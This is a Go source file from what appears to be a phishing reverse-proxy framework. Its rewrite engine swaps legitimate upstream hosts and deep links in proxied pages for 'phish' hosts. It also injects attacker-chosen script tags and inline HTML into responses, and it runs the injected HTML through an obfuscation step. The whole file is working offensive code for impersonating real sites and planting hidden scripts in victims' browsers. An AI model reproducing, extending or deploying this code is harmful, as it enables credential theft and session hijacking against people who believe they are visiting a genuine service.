// ── proxy/rewrite.go ────────────────────────────────────────
package proxy

import (
	"regexp"
	"strings"
)

// rewriteRule is the compiled form of a RewriteRule.
type rewriteRule struct {
	trigger    Trigger
	search     string
	replace    string
	mimes      []string
	regex      bool
	re         *regexp.Regexp
	inject     string
	injectHTML string
}

// urlRewrite is one compiled rewrite.urls entry: a literal upstream URL
// fragment and the phish-host replacement it maps to.
type urlRewrite struct {
	orig  string
	phish string
}

// compileRewrites flattens the phishlet's rewrite block into the runtime form.
// URLs entries are matched literally, longest first, so a specific deep link
// wins over a bare host.
func (e *Engine) compileRewrites(p *Phishlet) {
	e.rewriteRules = make([]rewriteRule, 0, len(p.Rewrite.Rules))
	for i := range p.Rewrite.Rules {
		r := &p.Rewrite.Rules[i]
		rr := rewriteRule{
			trigger:    r.Trigger,
			search:     r.Search,
			replace:    r.Replace,
			mimes:      r.Mimes,
			regex:      r.Options.Regex,
			re:         r.re,
			inject:     r.Options.InjectJS,
			injectHTML: r.Options.InjectHTML,
		}
		e.rewriteRules = append(e.rewriteRules, rr)
	}

	e.urlRewrites = make([]urlRewrite, 0, len(p.Rewrite.URLs))
	for _, u := range p.Rewrite.URLs {
		orig := strings.TrimSpace(u)
		if orig == "" {
			continue
		}
		phish := e.toPhishURL(orig)
		if phish == orig {
			continue
		}
		e.urlRewrites = append(e.urlRewrites, urlRewrite{orig: orig, phish: phish})
	}
	// Longest literal first so /a/b/c is rewritten before /a/b.
	for i := 1; i < len(e.urlRewrites); i++ {
		for j := i; j > 0 && len(e.urlRewrites[j].orig) > len(e.urlRewrites[j-1].orig); j-- {
			e.urlRewrites[j], e.urlRewrites[j-1] = e.urlRewrites[j-1], e.urlRewrites[j]
		}
	}
}

// toPhishURL swaps the upstream host of a URL for its phish host, keeping
// scheme, path, query and fragment. Unknown hosts are returned unchanged.
func (e *Engine) toPhishURL(raw string) string {
	rest := raw
	scheme := ""
	for _, s := range []string{"https://", "http://", "wss://", "ws://"} {
		if strings.HasPrefix(strings.ToLower(rest), s) {
			scheme = rest[:len(s)]
			rest = rest[len(s):]
			break
		}
	}
	host := rest
	tail := ""
	if i := strings.IndexAny(rest, "/?#"); i != -1 {
		host = rest[:i]
		tail = rest[i:]
	}
	phish, ok := e.reverseHost[strings.ToLower(host)]
	if !ok {
		return raw
	}
	return scheme + phish + tail
}

// applyURLRewrites swaps every allow-listed upstream URL in body for its phish
// equivalent. Runs before the auto host pairs so an explicit deep link wins.
func (e *Engine) applyURLRewrites(body string) string {
	if len(e.urlRewrites) == 0 || !strings.Contains(body, "://") {
		return body
	}
	for _, u := range e.urlRewrites {
		if strings.Contains(body, u.orig) {
			body = strings.ReplaceAll(body, u.orig, u.phish)
		}
	}
	return body
}

// applyRewriteRules runs the scoped rules whose trigger matches this response.
// A rule's replace may use {hostname} or {{proxy_domain}} for the phish host.
// A rule with inject_js splices the script tag in place of the search hit.
func (e *Engine) applyRewriteRules(body, origHost, phishHost, ct, path string) string {
	if len(e.rewriteRules) == 0 {
		return body
	}
	for i := range e.rewriteRules {
		r := &e.rewriteRules[i]
		if !r.trigger.MatchesHost(origHost) {
			continue
		}
		if !r.trigger.MatchesPath(path) {
			continue
		}
		if len(r.mimes) > 0 && !mimeMatches(ct, r.mimes) {
			continue
		}
		repl := strings.ReplaceAll(r.replace, "{hostname}", phishHost)
		repl = strings.ReplaceAll(repl, "{{proxy_domain}}", phishHost)
		if r.inject != "" {
			script := strings.ReplaceAll(r.inject, "{hostname}", phishHost)
			script = strings.ReplaceAll(script, "{{proxy_domain}}", phishHost)
			repl += "<script src=\"" + script + "\"></script>"
		}
		// inject_html lands inline, so a page can carry its own behaviour
		// without the proxy hosting a second file for it.
		if r.injectHTML != "" {
			inline := strings.ReplaceAll(r.injectHTML, "{hostname}", phishHost)
			inline = strings.ReplaceAll(inline, "{{proxy_domain}}", phishHost)
			inline = ObfuscateHTML(inline)
			repl += inline
		}
		switch {
		case r.regex && r.re != nil:
			body = r.re.ReplaceAllString(body, repl)
		case r.search != "":
			body = strings.ReplaceAll(body, r.search, repl)
		}
	}
	return body
}
